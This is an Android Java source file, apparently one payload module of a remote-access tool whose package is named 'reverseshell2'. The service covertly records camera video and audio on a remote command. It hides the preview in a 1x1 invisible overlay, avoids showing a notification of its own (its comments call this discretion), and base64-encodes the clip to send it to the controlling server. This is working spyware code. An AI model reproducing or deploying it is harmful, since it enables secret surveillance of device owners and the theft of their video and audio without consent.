package com.example.reverseshell2.Payloads;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.PixelFormat;
import android.hardware.Camera;
import android.media.CamcorderProfile;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.WindowManager;

import androidx.annotation.Nullable;

import com.example.reverseshell2.TcpClient;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * Enregistrement video en arriere-plan, compatible protocole multi-client.
 * [FIX] plus d'ecriture sur tcpConnection.out (null en multi-client) : les
 * statuts et la video (base64) sont renvoyes par frames via TcpClient.
 *
 * [FIX] SurfaceView + WindowManager.addView sont crees sur le thread principal
 * (la creation d'un SurfaceView exige un Looper : la faire sur le worker
 * levait "Can't create handler inside thread that has not called Looper.prepare()").
 * Camera.open/MediaRecorder restent sur le worker pour ne pas bloquer l'UI.
 *
 * [FIX] discretion : service de fond interne SANS foreground/notification
 * dediee (mainService est deja le service de premier plan de l'app). La video
 * temporaire reste dans le cache prive de l'app (invisible de la galerie /
 * stockage partage) et est supprimee des l'arret.
 */
public class videoRecorder extends Service {

    private static final String TAG = "videoRecorderClass";
    private static final int MAX_VIDEO_BYTES = 8 * 1024 * 1024;
    private static final long START_TIMEOUT_MS = 8000;

    private WindowManager windowManager;
    private SurfaceView surfaceView;
    private Camera camera = null;
    private MediaRecorder mediaRecorder = null;
    private File videoFile;
    private final Object lock = new Object();
    private boolean starting = false;
    private boolean recording = false;
    private int generation = 0;

    private static final ExecutorService WORKER =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "video-worker");
                t.setDaemon(true);
                return t;
            });

    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String ins = intent == null ? null : intent.getStringExtra("ins");
        Log.d(TAG, "onStartCommand ins=" + ins);

        if ("startFore".equals(ins)) {
            final String idStr = intent == null ? "" : intent.getStringExtra("cameraid");
            int camId;
            try {
                camId = Integer.parseInt(idStr == null ? "" : idStr.trim());
            } catch (Exception e) {
                TcpClient.sendFromService("video", "Usage: startVideo <cameraId> (voir camList).\n");
                
                stopSelf();
                return START_NOT_STICKY;
            }
            final int cameraID = camId;
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    Log.d(TAG, "worker startVideo cam=" + cameraID);
                    try {
                        startVideo(cameraID);
                    } catch (Throwable t) {
                        Log.e(TAG, "startVideo fatal", t);
                        TcpClient.sendFromService("video", "Erreur demarrage video : " + t + "\n");
                    }
                }
            });
        } else if ("stopFore".equals(ins)) {
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    try {
                        stopVideo();
                    } catch (Throwable t) {
                        Log.e(TAG, "stopVideo fatal", t);
                        TcpClient.sendFromService("video", "Erreur arret video : " + t + "\n");
                    }
                }
            });
        } else {
            
            stopSelf();
        }
        return START_NOT_STICKY;
    }

    private void startVideo(final int cameraID) {
        final int gen;
        synchronized (lock) {
            if (starting || recording) {
                TcpClient.sendFromService("video", "Enregistrement video deja en cours.\n");
                return;
            }
            starting = true;
            gen = ++generation;
            try {
                File outputDir = getApplicationContext().getCacheDir();
                videoFile = File.createTempFile("video_", ".mp4", outputDir);
            } catch (IOException e) {
                starting = false;
                generation++;
                TcpClient.sendFromService("video", "Erreur video : stockage cache inaccessible (" + e.getMessage() + ").\n");
                
                stopSelf();
                return;
            }
        }

        final WindowManager wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        if (wm == null) {
            failStart(gen, "Erreur video : WindowManager indisponible.\n");
            return;
        }

        // [FIX] SurfaceView + addView doivent tourner sur le main thread (Looper).
        mainHandler.post(new Runnable() {
            @Override
            public void run() {
                synchronized (lock) {
                    if (gen != generation || !starting) {
                        return;
                    }
                }
                final SurfaceView sv;
                try {
                    sv = new SurfaceView(getApplicationContext());
                } catch (Throwable e) {
                    Log.e(TAG, "SurfaceView creation error", e);
                    failStart(gen, "Erreur video : surface indisponible (" + e.getMessage() + ").\n");
                    return;
                }
                int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                        ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                        : WindowManager.LayoutParams.TYPE_TOAST;
                WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        1, 1, type,
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
                        PixelFormat.TRANSLUCENT);
                lp.gravity = Gravity.LEFT | Gravity.TOP;

                try {
                    wm.addView(sv, lp);
                    Log.d(TAG, "overlay ajoute (type=" + type + ")");
                } catch (Throwable e) {
                    Log.e(TAG, "addView error", e);
                    failStart(gen, "Erreur video : overlay impossible (" + e.getMessage() + ").\n");
                    return;
                }
                synchronized (lock) {
                    if (gen != generation || !starting) {
                        removeOverlay(wm, sv);
                        return;
                    }
                    windowManager = wm;
                    surfaceView = sv;
                }

                sv.getHolder().addCallback(new SurfaceHolder.Callback() {
                    @Override
                    public void surfaceCreated(final SurfaceHolder holder) {
                        Log.d(TAG, "surfaceCreated gen=" + gen);
                        // Camera/MediaRecorder sur le worker : pas de travail lourd sur l'UI.
                        WORKER.submit(new Runnable() {
                            @Override
                            public void run() {
                                try {
                                    startRecorderOnSurface(cameraID, holder, gen);
                                } catch (Throwable t) {
                                    Log.e(TAG, "startRecorderOnSurface fatal", t);
                                    failStart(gen, "Erreur demarrage video : " + t + "\n");
                                }
                            }
                        });
                    }

                    @Override
                    public void surfaceChanged(SurfaceHolder holder, int format, int width, int height) {
                    }

                    @Override
                    public void surfaceDestroyed(SurfaceHolder holder) {
                    }
                });

                // [FIX] watchdog : si la surface/camera ne demarre pas, on renvoie une erreur
                // claire au lieu de laisser la commande sans reponse.
                mainHandler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        failStart(gen, "Erreur video : la camera/surface n'a pas demarre dans le delai imparti.\n");
                    }
                }, START_TIMEOUT_MS);
            }
        });
    }

    private void startRecorderOnSurface(int cameraID, SurfaceHolder holder, int gen) {
        synchronized (lock) {
            if (gen != generation || !starting) {
                return;
            }
            try {
                Camera cam = Camera.open(cameraID);
                camera = cam;
                cam.unlock();
                MediaRecorder mr = buildRecorder(cam, cameraID, holder);
                mediaRecorder = mr;
                mr.start();
                recording = true;
                starting = false;
                Log.d(TAG, "enregistrement video demarre cam=" + cameraID);
                TcpClient.sendFromService("video",
                        "Enregistrement video demarre (camera " + cameraID + ").\n");
            } catch (Throwable e) {
                Log.e(TAG, "startRecorderOnSurface error", e);
                cleanupLocked();
                TcpClient.sendFromService("video", "Erreur demarrage video : " + e.getMessage() + "\n");
                
                stopSelf();
            }
        }
    }

    private MediaRecorder buildRecorder(Camera cam, int cameraID, SurfaceHolder holder) throws Exception {
        Exception firstError = null;
        for (int attempt = 0; attempt < 2; attempt++) {
            boolean withAudio = (attempt == 0);
            MediaRecorder mr = new MediaRecorder();
            try {
                mr.setCamera(cam);
                mr.setPreviewDisplay(holder.getSurface());
                if (withAudio) {
                    mr.setAudioSource(MediaRecorder.AudioSource.CAMCORDER);
                }
                mr.setVideoSource(MediaRecorder.VideoSource.CAMERA);
                if (withAudio) {
                    boolean profileSet = false;
                    int[] qualities = new int[]{
                            CamcorderProfile.QUALITY_480P,
                            CamcorderProfile.QUALITY_LOW,
                            CamcorderProfile.QUALITY_HIGH
                    };
                    for (int q : qualities) {
                        if (CamcorderProfile.hasProfile(cameraID, q)) {
                            mr.setProfile(CamcorderProfile.get(cameraID, q));
                            profileSet = true;
                            break;
                        }
                    }
                    if (!profileSet) {
                        configureManual(mr, true);
                    }
                } else {
                    configureManual(mr, false);
                }
                mr.setOutputFile(videoFile.getAbsolutePath());
                mr.prepare();
                return mr;
            } catch (Throwable t) {
                try {
                    mr.reset();
                } catch (Throwable ignored) {
                }
                try {
                    mr.release();
                } catch (Throwable ignored) {
                }
                if (attempt == 0) {
                    firstError = (t instanceof Exception) ? (Exception) t : new Exception(t.getMessage());
                    Log.w(TAG, "Echec video avec audio, nouvel essai sans audio : " + t.getMessage());
                } else {
                    if (firstError != null) {
                        throw firstError;
                    }
                    throw (t instanceof Exception) ? (Exception) t : new Exception(t.getMessage());
                }
            }
        }
        throw new Exception("Configuration camera impossible");
    }

    private static void configureManual(MediaRecorder mr, boolean withAudio) {
        mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        mr.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
        mr.setVideoSize(640, 480);
        mr.setVideoFrameRate(15);
        mr.setVideoEncodingBitRate(500000);
        if (withAudio) {
            mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            mr.setAudioEncodingBitRate(64000);
            mr.setAudioSamplingRate(44100);
        }
    }

    private void failStart(int gen, String message) {
        boolean shouldSend;
        synchronized (lock) {
            if (gen != generation || !starting) {
                return;
            }
            Log.d(TAG, "failStart: " + message.trim());
            cleanupLocked();
            shouldSend = true;
        }
        if (shouldSend) {
            TcpClient.sendFromService("video", message);
            
            stopSelf();
        }
    }

    private void stopVideo() {
        MediaRecorder mr;
        Camera cam;
        WindowManager wm;
        SurfaceView sv;
        File file;
        boolean hadRecorder;
        synchronized (lock) {
            generation++;
            mr = mediaRecorder;
            cam = camera;
            wm = windowManager;
            sv = surfaceView;
            file = videoFile;
            hadRecorder = recording || starting || mr != null || cam != null;
            mediaRecorder = null;
            camera = null;
            windowManager = null;
            surfaceView = null;
            videoFile = null;
            recording = false;
            starting = false;
        }

        boolean stopped = true;
        if (mr != null) {
            try {
                mr.stop();
            } catch (Throwable e) {
                stopped = false;
                Log.e(TAG, "MediaRecorder.stop error", e);
            }
            try {
                mr.reset();
            } catch (Throwable ignored) {
            }
            try {
                mr.release();
            } catch (Throwable ignored) {
            }
        }
        if (cam != null) {
            try {
                cam.lock();
            } catch (Throwable ignored) {
            }
            try {
                cam.release();
            } catch (Throwable ignored) {
            }
        }
        removeOverlay(wm, sv);

        if (!hadRecorder) {
            TcpClient.sendFromService("video", "Aucun enregistrement video en cours.\n");
            
            stopSelf();
            return;
        }

        if (stopped && file != null && file.exists() && file.length() > 0) {
            try {
                if (file.length() > MAX_VIDEO_BYTES) {
                    TcpClient.sendFromService("video",
                            "Video trop volumineuse (" + file.length() + " octets) : non envoyee.\n");
                } else {
                    byte[] data = readFile(file);
                    String encoded = Base64.encodeToString(data, Base64.NO_WRAP);
                    TcpClient.sendFromService("stopvideo-data", encoded);
                }
            } catch (Throwable e) {
                Log.e(TAG, "read video error", e);
                TcpClient.sendFromService("video", "Erreur lecture video : " + e.getMessage() + "\n");
            }
        } else {
            TcpClient.sendFromService("video", "Enregistrement video vide ou echec.\n");
        }
        if (file != null) {
            file.delete();
        }
        
        stopSelf();
    }

    /** Retire l'overlay sur le main thread (obligatoire pour WindowManager). */
    private void removeOverlay(final WindowManager wm, final SurfaceView sv) {
        if (wm == null || sv == null) {
            return;
        }
        Runnable r = new Runnable() {
            @Override
            public void run() {
                try {
                    wm.removeViewImmediate(sv);
                } catch (Throwable ignored) {
                }
            }
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            r.run();
        } else {
            mainHandler.post(r);
        }
    }

    private void cleanupLocked() {
        generation++;
        MediaRecorder mr = mediaRecorder;
        Camera cam = camera;
        WindowManager wm = windowManager;
        SurfaceView sv = surfaceView;
        File file = videoFile;
        mediaRecorder = null;
        camera = null;
        windowManager = null;
        surfaceView = null;
        videoFile = null;
        recording = false;
        starting = false;
        if (mr != null) {
            try {
                mr.reset();
            } catch (Throwable ignored) {
            }
            try {
                mr.release();
            } catch (Throwable ignored) {
            }
        }
        if (cam != null) {
            try {
                cam.lock();
            } catch (Throwable ignored) {
            }
            try {
                cam.release();
            } catch (Throwable ignored) {
            }
        }
        removeOverlay(wm, sv);
        if (file != null) {
            file.delete();
        }
    }

    private static byte[] readFile(File file) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (FileInputStream in = new FileInputStream(file)) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) {
                bos.write(buf, 0, n);
            }
        }
        return bos.toByteArray();
    }

    @Override
    public void onDestroy() {
        synchronized (lock) {
            cleanupLocked();
        }
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
